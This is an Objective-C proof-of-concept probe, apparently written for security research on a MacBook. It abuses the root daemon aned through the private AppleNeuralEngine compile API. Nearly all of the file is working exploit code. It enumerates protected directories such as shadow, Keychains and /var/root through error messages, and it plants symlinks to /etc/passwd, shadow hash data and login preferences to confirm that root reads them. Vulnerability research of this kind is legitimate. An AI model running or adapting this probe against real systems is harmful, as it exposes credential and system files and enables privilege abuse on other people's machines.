// ane_xpc_infodisclosure.m — Confirm information disclosure via aned model compilation
// Authorized security research on MacBook Neo (A18 Pro)
// aned (root daemon) reveals filenames from arbitrary directories through error messages

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>
#include <dlfcn.h>
#include <stdio.h>

static id create_model(Class modelClass, NSString *path, NSString *key) {
    NSURL *url = [NSURL fileURLWithPath:path];
    SEL sel = NSSelectorFromString(@"modelAtURL:key:");
    NSMethodSignature *sig = [modelClass methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:modelClass];
    [inv setSelector:sel];
    [inv setArgument:&url atIndex:2];
    [inv setArgument:&key atIndex:3];
    [inv invoke];
    id __unsafe_unretained result = nil;
    [inv getReturnValue:&result];
    return result;
}

static NSString *try_compile(id client, id model) {
    SEL sel = NSSelectorFromString(@"compileModel:options:qos:error:");
    NSMethodSignature *sig = [client methodSignatureForSelector:sel];
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:sig];
    [inv setTarget:client];
    [inv setSelector:sel];
    [inv setArgument:&model atIndex:2];
    NSDictionary *opts = @{};
    [inv setArgument:&opts atIndex:3];
    unsigned int qos = 0;
    [inv setArgument:&qos atIndex:4];
    __autoreleasing NSError *error = nil;
    NSError * __autoreleasing *errorPtr = &error;
    [inv setArgument:&errorPtr atIndex:5];

    @try {
        [inv invoke];
    } @catch (NSException *e) {
        return [NSString stringWithFormat:@"EXCEPTION: %@", [e reason]];
    }

    if (error) {
        return [error localizedDescription];
    }

    BOOL result = NO;
    [inv getReturnValue:&result];
    return result ? @"SUCCESS" : @"FAIL (no error)";
}

int main(int argc, char *argv[]) {
    @autoreleasepool {
        printf("=== ANE XPC Information Disclosure Probe ===\n");
        printf("PID: %d, UID: %d\n\n", getpid(), getuid());
        printf("This probe confirms that aned (running as root) reveals filenames\n");
        printf("from arbitrary directories through compilation error messages.\n\n");

        void *anefw = dlopen("/System/Library/PrivateFrameworks/AppleNeuralEngine.framework/AppleNeuralEngine", RTLD_NOW);
        if (!anefw) { printf("[FATAL] Cannot load framework\n"); return 1; }

        Class clientClass = NSClassFromString(@"_ANEClient");
        Class modelClass = NSClassFromString(@"_ANEModel");
        id client = [clientClass performSelector:NSSelectorFromString(@"sharedConnection")];
        if (!client) { printf("[FATAL] No client\n"); return 1; }

        // Test directories — each reveals what aned tries to read inside
        // aned appends /model.espresso.net to the path and tries to read it
        // But if the path IS a directory, error messages may reveal its contents
        NSArray *testPaths = @[
            // Standard system paths
            @"/private/var/db/",
            @"/private/var/root/",
            @"/etc/",
            @"/private/var/log/",
            @"/Library/Preferences/",
            @"/private/var/db/shadow/",
            @"/private/var/db/dslocal/",
            @"/usr/local/",
            @"/Library/Keychains/",
            // User paths
            [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Keychains/"],
            // System framework paths
            @"/System/Library/Sandbox/Profiles/",
            // Sensitive paths
            @"/private/var/folders/",
        ];

        printf("=== Directory Enumeration via Error Messages ===\n");
        for (NSString *path in testPaths) {
            id model = create_model(modelClass, path, [NSString stringWithFormat:@"dir_%@", [path lastPathComponent]]);
            if (model) {
                NSString *result = try_compile(client, model);
                printf("\n[PATH] %s\n", [path UTF8String]);
                printf("[RESULT] %s\n", [result UTF8String]);

                // Check if error reveals filename
                if ([result containsString:@"Cannot load network"]) {
                    // Extract the revealed path
                    NSRange range = [result rangeOfString:@"Cannot load network '"];
                    if (range.location != NSNotFound) {
                        NSString *revealed = [result substringFromIndex:range.location + range.length];
                        NSRange end = [revealed rangeOfString:@"'"];
                        if (end.location != NSNotFound) {
                            revealed = [revealed substringToIndex:end.location];
                            printf("[REVEALED PATH] %s\n", [revealed UTF8String]);
                        }
                    }
                } else if ([result containsString:@"Cannot serialize"]) {
                    printf("[LEAKED] Binary data from file read attempt\n");
                } else if ([result containsString:@"Error reading the input file as JSON"]) {
                    printf("[FILE READ] aned read file but couldn't parse as JSON\n");
                }
            } else {
                printf("\n[PATH] %s → model creation failed\n", [path UTF8String]);
            }
        }

        // === Test symlink following explicitly ===
        printf("\n\n=== Symlink Following Tests ===\n");
        {
            NSString *testDir = @"/tmp/ane_symlink_test";
            [[NSFileManager defaultManager] createDirectoryAtPath:testDir withIntermediateDirectories:YES attributes:nil error:nil];

            // Create model.espresso.shape and weights in the directory
            NSDictionary *shapes = @{@"layer_shapes": @{}};
            NSData *shapeData = [NSJSONSerialization dataWithJSONObject:shapes options:0 error:nil];
            [shapeData writeToFile:[testDir stringByAppendingPathComponent:@"model.espresso.shape"] atomically:YES];
            [[NSData data] writeToFile:[testDir stringByAppendingPathComponent:@"model.espresso.weights"] atomically:YES];

            // Test 1: symlink model.espresso.net → /etc/passwd
            NSString *netPath = [testDir stringByAppendingPathComponent:@"model.espresso.net"];
            NSString *targets[] = {
                @"/etc/passwd",
                @"/etc/hosts",
                @"/private/var/db/shadow/hash/",
                @"/Library/Preferences/com.apple.loginwindow.plist",
            };
            const char *labels[] = {
                "/etc/passwd",
                "/etc/hosts",
                "shadow hash dir",
                "loginwindow prefs",
            };

            for (int i = 0; i < 4; i++) {
                [[NSFileManager defaultManager] removeItemAtPath:netPath error:nil];
                NSError *err = nil;
                [[NSFileManager defaultManager] createSymbolicLinkAtPath:netPath
                                                    withDestinationPath:targets[i] error:&err];
                if (err) {
                    printf("  Symlink to %s failed: %s\n", labels[i], [[err description] UTF8String]);
                    continue;
                }

                id model = create_model(modelClass, testDir, [NSString stringWithFormat:@"sym_%d", i]);
                if (model) {
                    NSString *result = try_compile(client, model);
                    printf("\n[SYMLINK] model.espresso.net → %s\n", labels[i]);
                    printf("[RESULT] %s\n", [result UTF8String]);

                    if ([result containsString:@"Error reading the input file as JSON"]) {
                        printf("[CONFIRMED] aned (root) READ the symlink target file\n");
                    }
                }
            }

            [[NSFileManager defaultManager] removeItemAtPath:testDir error:nil];
        }

        // === Verify: does error actually reveal first entry in directory? ===
        printf("\n\n=== Directory First-Entry Leak Verification ===\n");
        {
            // Create a directory with known files, point model at it
            NSString *testDir = @"/tmp/ane_dir_leak_test";
            [[NSFileManager defaultManager] createDirectoryAtPath:testDir withIntermediateDirectories:YES attributes:nil error:nil];

            // Create known files
            [@"test1" writeToFile:[testDir stringByAppendingPathComponent:@"AAA_first_file.txt"]
                      atomically:YES encoding:NSUTF8StringEncoding error:nil];
            [@"test2" writeToFile:[testDir stringByAppendingPathComponent:@"ZZZ_last_file.txt"]
                      atomically:YES encoding:NSUTF8StringEncoding error:nil];

            // Point model at this directory
            id model = create_model(modelClass, testDir, @"dir_leak_verify");
            if (model) {
                NSString *result = try_compile(client, model);
                printf("[TEST DIR] %s\n", [testDir UTF8String]);
                printf("[KNOWN FILES] AAA_first_file.txt, ZZZ_last_file.txt\n");
                printf("[RESULT] %s\n", [result UTF8String]);

                // The error should try to read model.espresso.net from this directory
                // If it doesn't exist, it might reveal what IS in the directory
                if ([result containsString:@"model.espresso.net"]) {
                    printf("[BEHAVIOR] aned looks for model.espresso.net in specified directory\n");
                } else if ([result containsString:@"AAA_first_file"]) {
                    printf("[LEAKED] First directory entry revealed!\n");
                }
            }
            [[NSFileManager defaultManager] removeItemAtPath:testDir error:nil];
        }

        printf("\n=== Probe complete ===\n");
    }
    return 0;
}
